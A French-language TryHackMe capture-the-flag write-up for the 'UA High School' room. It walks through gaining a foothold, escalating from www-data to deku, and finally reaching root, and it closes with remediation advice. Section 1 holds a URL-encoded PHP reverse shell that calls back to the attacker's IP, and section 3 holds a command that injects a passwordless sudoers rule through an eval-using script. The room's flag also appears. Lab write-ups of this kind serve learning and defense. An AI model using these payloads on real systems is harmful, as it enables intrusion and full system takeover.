# TryHackMe — UA High School

## Objectif

Obtenir un accès initial au serveur, effectuer une élévation horizontale de privilèges vers l'utilisateur `deku`, puis une élévation verticale jusqu'à `root`.

## 1. Initial Access — Command Injection

L'énumération de l'application web a permis d'identifier un paramètre vulnérable :

```text
http://10.80.179.246/assets/?cmd=
```

Le paramètre `cmd` permettait d'exécuter des commandes système côté serveur.

Pour confirmer cette vulnérabilité et obtenir un shell interactif, j'ai utilisé une connexion inversée :

```text
http://10.80.179.246/assets/?cmd=php -r '%24sock%3Dfsockopen("192.168.130.110"%2C4444)%3Bexec("sh <%263 >%263 2>%263")%3B'
```

Après avoir préparé un listener sur le port 4444, j'ai obtenu un shell sous l'utilisateur :

```bash
whoami
# www-data
```

Cette étape a confirmé une vulnérabilité de type OS Command Injection.

## 2. Horizontal Privilege Escalation — De www-data à deku

L'énumération du système a permis de découvrir plusieurs éléments intéressants.

### 2.1 Découverte de l'image One For All

Dans les ressources du site, j'ai identifié deux images, notamment `oneforall.jpg`.

Après téléchargement :

```bash
wget http://10.80.179.246:8000/oneforall.jpg
```

L'analyse hexadécimale a révélé une incohérence entre l'extension et la signature du fichier.

```bash
xxd -l 100 oneforall.jpg
```

Le fichier commençait par :

```text
89 50 4E 47 0D 0A 1A 0A
```

Cette signature correspond au format PNG, alors que le fichier portait une extension JPEG.

J'ai donc corrigé les 12 premiers octets afin de restaurer une signature JPEG :

```bash
printf '\xFF\xD8\xFF\xE0\x00\x10\x4A\x46\x49\x46\x00\x01' |
dd of=oneforall.jpg bs=1 count=12 conv=notrunc
```

Cette manipulation a permis de poursuivre l'analyse du fichier avec les outils de stéganographie.

### 2.2 Récupération de la passphrase

L'énumération a également révélé le fichier :

```text
/var/www/Hidden_Content/passphrase.txt
```

Son contenu était encodé en Base64 :

```text
QWxsbWlnaHRGb3JFdmVyISEhCg==
```

Décodage :

```bash
echo 'QWxsbWlnaHRGb3JFdmVyISEhCg==' | base64 -d
```

Résultat :

```text
AllmightForEver!!!
```

Cette passphrase, associée aux éléments découverts dans l'image One For All, a permis d'accéder au compte `deku`.

```bash
su deku
```

## 3. Vertical Privilege Escalation — De deku à root

Une fois connecté sous `deku`, j'ai commencé par examiner les permissions sudo :

```bash
sudo -l
```

Résultat :

```text
User deku may run the following commands:
    (ALL) /opt/NewComponent/feedback.sh
```

Le compte pouvait exécuter `/opt/NewComponent/feedback.sh` avec les privilèges de n'importe quel utilisateur, notamment root.

### 3.1 Analyse de feedback.sh

L'analyse du script a révélé une validation incomplète des entrées utilisateur et surtout l'utilisation de `eval` :

```bash
read feedback

if [[ "$feedback" != *"\`"* &&
      "$feedback" != *")"* &&
      "$feedback" != *"\$("* &&
      "$feedback" != *"|"* &&
      "$feedback" != *"&"* &&
      "$feedback" != *";"* &&
      "$feedback" != *"?"* &&
      "$feedback" != *"!"* &&
      "$feedback" != *"\\"* ]]; then

    echo "It is This:"
    eval "echo $feedback"

    echo "$feedback" >> /var/log/feedback.txt
    echo "Feedback successfully saved."
else
    echo "Invalid input. Please provide a valid input."
fi
```

La commande suivante constituait le point vulnérable :

```bash
eval "echo $feedback"
```

L'entrée utilisateur était réinterprétée comme du code Bash. Malgré le filtrage de certains caractères, des constructions shell restaient exploitables.

### 3.2 Exploitation

L'exécution du script via sudo permettait de faire interpréter l'entrée avec les privilèges root.

L'injection a permis de modifier la configuration sudo afin d'accorder à `deku` des privilèges sans mot de passe :

```bash
echo 'deku ALL=NOPASSWD: ALL > /etc/sudoers.d/deku' |
sudo /opt/NewComponent/feedback.sh
```

J'ai ensuite obtenu un shell root :

```bash
sudo -i
```

Vérification :

```bash
whoami
# root
```

## 4. Récupération du flag

```bash
cat /root/root.txt
```

Résultat :

```text
THM{Y0U_4r3_7h3_NUm83r_1_H3r0}
```

## 5. Conclusion

Cette machine m'a permis de travailler sur une chaîne complète d'exploitation :

1. Identification d'une OS Command Injection dans une application web.
2. Obtention d'un reverse shell sous `www-data`.
3. Analyse d'une image dont la signature ne correspondait pas à l'extension.
4. Recherche et récupération d'une passphrase pour progresser vers `deku`.
5. Énumération des permissions sudo.
6. Exploitation d'une injection de commandes Bash liée à l'utilisation de `eval`.
7. Obtention d'un shell root.

**Le principal enseignement :** une validation basée sur une liste noire de caractères ne protège pas correctement une application lorsqu'une entrée utilisateur est ensuite passée à `eval`. Combinée à une règle sudo trop permissive, cette erreur peut conduire à une compromission complète du système.

## 6. Remediation

Pour prévenir ce type de compromission, plusieurs mesures de sécurité sont recommandées :

- **Command Injection :** éviter l'exécution directe de commandes système à partir de paramètres utilisateur et privilégier des fonctions natives sécurisées.
- **Stéganographie et fichiers :** vérifier les signatures réelles des fichiers téléversés, leur type MIME et leur contenu.
- **Gestion des identifiants :** protéger les mots de passe et passphrases, éviter leur stockage en clair ou sous forme simplement encodée.
- **Permissions sudo :** appliquer le principe du moindre privilège et limiter strictement les commandes exécutables avec `sudo`.
- **Injection via eval :** supprimer l'utilisation de `eval` sur des entrées utilisateur et privilégier une validation par liste blanche.

Ces mesures réduisent les risques d'exécution de commandes arbitraires et d'élévation de privilèges jusqu'à root.
